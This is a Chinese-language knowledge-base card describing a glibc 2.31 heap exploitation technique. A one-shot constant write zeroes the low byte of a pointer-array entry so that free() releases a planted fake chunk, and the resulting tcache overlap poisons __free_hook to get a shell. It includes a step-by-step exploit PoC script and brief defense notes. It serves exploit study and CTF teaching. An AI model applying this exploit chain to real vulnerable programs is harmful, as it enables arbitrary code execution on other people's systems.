---
id: binary-pwn-heap-one-shot-constant-write-pointer-lowbyte-fake-chunk-freehook
title: 一次性固定值任意写改写指针数组条目低字节：把 free 重定向到受控块内伪造 chunk，重叠后 tcache 毒化 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: one-shot-constant-write-pointer-lowbyte-fake-chunk
tags:
- pwn
- heap
- arbitrary-write
- constant-write
- fake-chunk
- tcache
- overlap
- free-hook
- glibc231
affected_versions: glibc 2.31
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1134
  verified_at: '2026-12-13T08:29:22+08:00'
  notes: 已对照原文(无图片)核对：*buf=0xA2C2A写4字节、目标&ptr[4]-3使常量00落在条目最低字节将ptr[4]由0x..b0零化为fake chunk user 0x..00、fake header size 0x311预埋在chunk0偏移0x58、free(4)入tcache 0x310、free(6)/free(5)后add(0x308)重叠改写chunk5 next为__free_hook、两发0x108写/bin/sh与system、free(8)触发，与原文完整exp逐句一致；affected_versions glibc 2.31按原文libc-2.31及无safe-linking/__free_hook前提保留；无source字段、标题别名正文无比赛名
url: /docs/binary/pwn/heap/binary-pwn-heap-one-shot-constant-write-pointer-lowbyte-fake-chunk-freehook/
draft: false
kb_aliases:
- 一次任意写常量改指针低字节
- ptr-3 写常量
- 固定值写零化低字节
- 伪造 chunk 释放造 overlap
- chunk 内 fake chunk tcache
- tcache 劫持 __free_hook
---

## 一句话结论

堆菜单只提供一次“把固定 4 字节常量写到任意地址”的机会、且指针数组在 `.bss` 时，可把写入地址选为目标条目减 3 字节：常量最高字节 `\x00` 恰好覆盖条目的最低字节，使保存的 chunk 指针按低字节值前移，落到事先在某个受控 chunk 内部布置的 fake chunk 头部的 user 区；随后对条目执行 `free` 就把这个伪造的大块释放进 tcache，与后续 chunk 重叠，再用重叠分配改写已释放 chunk 的 tcache `next` 指针到 `__free_hook`，写入 `system` 后释放内容为 `/bin/sh` 的块即可 getshell。

## 原理

- **固定值写的“错位”用法**：`*buf = 0xA2C2A` 只写 4 字节。目标选为 `&ptr[i] - 3` 时，常量字节 `2a 2c 0a 00` 覆盖 `ptr[i]-3` 到 `ptr[i]`：最高字节 `00` 落在 `ptr[i]` 的最低位，人工制造一次“低字节清零”的部分覆盖；`ptr[i]` 从原 chunk user 地址（如 `0x...b0`）前移到低字节为 0 的地址（如 `0x...00`），正好等于 fake chunk user。
- **fake chunk 预埋**：在最早申请的受控块里按偏移写入 fake header（prev_size=0、size=0x311，`prev_inuse` 置位），使 `fake_user = fake_header + 0x10` 的地址与“清零低字节后的 ptr 值”对齐；fake chunk 的大小覆盖其后已申请的多个 0x110 块（本例 0x310 覆盖 chunk4/5/6）。
- **释放伪造块造重叠**：`free(ptr[i])` 只看 fake header 的 size 字段，把 0x310 块放进 tcache（glibc 2.31 tcache 上限 0x410，0x310 合法）；该块与真实 chunk4/5/6 重叠，后续从该 tcache 分配即可同时改写这些 chunk 的 size 字段和 user 数据。
- **tcache 链毒化**：先释放两个 0x110 chunk 进 tcache（链头为 chunk5），再从 fake 大块分配 0x308 拿到重叠写窗口，把 chunk5 的 tcache `next` 改成 `__free_hook`；之后两次 `add(0x108)`：第一次返回 chunk5（写入 `/bin/sh`），第二次返回 `__free_hook`（写入 `system`），最后释放含 `/bin/sh` 的块触发 `__free_hook = system`。
- **为什么成立**：用户可控的固定常量写虽然“写什么”固定，但“写哪里”任意；把常量的零字节错位到指针最低位，就把定值写变成了对指针的低位裁剪；而 `free` 只信任块头 size，堆内的伪造头部只要地址能被存进指针数组就能被释放，从而产生合法分配器无法察觉的重叠。

## 触发条件

- 菜单堆存在一次且仅一次的任意地址写，写入值为编译期常量（如 `0x0A2C2A`，其 4 字节表示含 `0x00` 高位字节）。
- chunk 指针存于 `.bss` 指针数组，地址可由 PIE 泄露推导；程序按数组条目直接 `free`，不做地址合法性校验。
- 可控 chunk 内能预埋 fake header，且 fake user 地址的低字节为 0，可被原指针零化低字节后精确命中。
- glibc 2.31（tcache 允许 0x310 大小、`__free_hook` 存在、tcache next 无 safe-linking 加密）。

## 利用步骤

1. 先泄 PIE（如负索引 show 自指针）与 libc（unsorted 大块分割残留），确定 `ptr` 数组、`__free_hook`、`system` 地址。
2. 布局堆：`add(0x108, payload0)`，`payload0` 在偏移 0x58 写 `0x311` 预埋 fake header；`add(0x500)`、`add(0x108)`、`add(0x108)`；`free(0x500)` 进 unsorted 后 `add(0x108)` 分割并泄 libc；再补 `add(0x108)` 块，使 fake 0x310 覆盖后续多个 0x110 块。
3. 执行一次任意写：`edit(pack(ptr[i]_地址 - 3))`，使常量高位 `0x00` 落在目标条目最低字节，`ptr[i]` 前移到 fake chunk user。
4. `free(i)` 把 fake 0x310 块放进 tcache。
5. `free` 相邻两个 0x110 块（本例先 6 后 5，链头 chunk5）；`add(0x308, payload1)` 从 fake 块分配，`payload1` 重写这些块的 size=0x111，并在 chunk5 user 处写 `__free_hook` 作为 tcache next。
6. `add(0x108, "/bin/sh")` 取回 chunk5，`add(0x108, p64(system))` 取回 `__free_hook` 并写 `system`，`free("/bin/sh" 块)` 触发 shell。

## PoC

```python
# 1) 泄漏阶段（负索引 show + unsorted 残块），略
# 2) 堆布局：fake header 预埋在 chunk0，size 0x310 覆盖后续块
payload0 = flat({0x58: pack(0x311)}, filler=b"\x00")
add(0x108, payload0)
add(0x500, b"1")
add(0x108, b"2")
add(0x108, b"3")
free(1)
add(0x108, b"4" * 7)
add(0x108, b"5")
add(0x108, b"6")

# 3) 一次固定值任意写：写 ptr[目标]-3，零化条目最低字节
edit(pack(elf.address + 0x4068 - 3 + 24))   # 按实际 ptr 布局调整条目与偏移
free(4)                                      # free 伪造 0x310 块进 tcache

# 4) 重叠窗口内毒化 tcache next
payload1 = flat({
    0xa8: pack(0x111),
    0x1b8: pack(0x111),
    0x1c0: pack(libc.sym.__free_hook) + pack(0xdeadbeef),
}, filler=b"\x00")
free(6)
free(5)
add(0x308, payload1)

# 5) 取 chunk5 写 /bin/sh，取 __free_hook 写 system，free 触发
add(0x108, b"/bin/sh\x00")
add(0x108, pack(libc.sym.system))
free(8)
```

## 变体与关联

- 同一“一次任意写常量”原语也可用于改 libc 的 `mp_.tcache_bins`，让超大 chunk 也进 tcache 后打越界 entries（本卡与那条链的区别在于：本卡把常量当部分指针覆盖用，不依赖 libc 全局数据）。
- 若常量低字节本身不是 0，可按字节拆解把目标指针裁剪到任意低位（选择写入位置与常量字节对应）。
- 负索引 OOB free 可在无需常量写的情况下直接释放 `.bss` 里的伪造指针，但同样需要合法 fake header。

## 检测与防御

- `free` 前校验待释放指针必须属于已记录分配区间（arena 检查无法发现“合法 size 的伪造块”）。
- 指针数组条目写入后加完整性校验；任何一次写操作都做范围/对齐检查，禁止写入数组条目的中间/相邻字节（按字节粒度校验）。
- tcache 开启 safe-linking（glibc ≥ 2.32）可阻断 next 指针的明文篡改；升级 libc 去掉 `__free_hook`。

## 参考手法

- 无
